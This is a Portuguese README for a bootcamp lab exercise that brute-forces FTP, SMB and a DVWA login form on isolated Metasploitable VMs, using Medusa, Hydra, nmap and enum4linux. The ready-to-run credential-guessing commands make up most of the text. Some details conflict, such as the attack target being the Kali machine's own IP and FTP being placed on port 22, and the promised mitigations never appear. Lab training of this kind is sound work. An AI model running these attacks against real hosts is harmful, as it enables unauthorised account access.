# publico
DIO - Santander Challenger - CyberSecurity 2025

Desafio - Descrição do Desafio
Implementar, documentar e compartilhar um projeto prático utilizando Kali Linux e a ferramenta Medusa, em conjunto com ambientes vulneráveis (por exemplo, Metasploitable 2 e DVWA), para simular cenários de ataque de força bruta e exercitar medidas de prevenção.

Configurar o ambiente: duas VMs (Kali Linux e Metasploitable 2) no VirtualBox, com rede interna (host-only).

Executar ataques simulados: força bruta em FTP, automação de tentativas em formulário web (DVWA) e password spraying em SMB com enumeração de usuários.

Documentar os testes: wordlists simples, comandos utilizados, validação de acessos e recomendações de mitigação.

Segue:

VM 1 (Atacante): Kali Linux (última versão estável).
VM 2 (Alvo): Metasploitable 2 (serviços vulneráveis de FTP, SMB, etc.); e 
VM 3 (Alvo) com DVWA - rodando em Metasploitable com DVWA configurada.
Rede VirtualBox: Host-only (ou internal network) para isolar o tráfego entre VMs e evitar exposição à rede externa.
Endereçamento IP: 
Kali: 192.168.56.101
Metasploitable: 192.168.56.102
DVWA: 192.168.56.103

Criando wordlist.txt - nano worlist.txt [admin, supervisor, root]; e
Criando password.txt - nano password.txt [admin, admin123, password].

Identificar IPs/serviços
# Scanner simples para descobrir serviços
nmap -sV -p 21,22,80,139,445 192.168.56.0/24

Força bruta FTP com Medusa
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -T 8

Password spraying / brute force SMB (usuários enumerados)
enum4linux -a 192.168.56.101
testei smbclient -L //192.168.56.101 -N
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M smbnt -T 8

Ataque a formulário web (DVWA) — usar Hydra para http-post-form
hydra -l admin -P wordlist.txt 192.168.56.103 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=incorrect" -t 8

Pós-exploit
ftp 192.168.56.101 - user: admin password: admin123 porta 22
smbclient //192.168.56.101/share -U found_user%found_pass
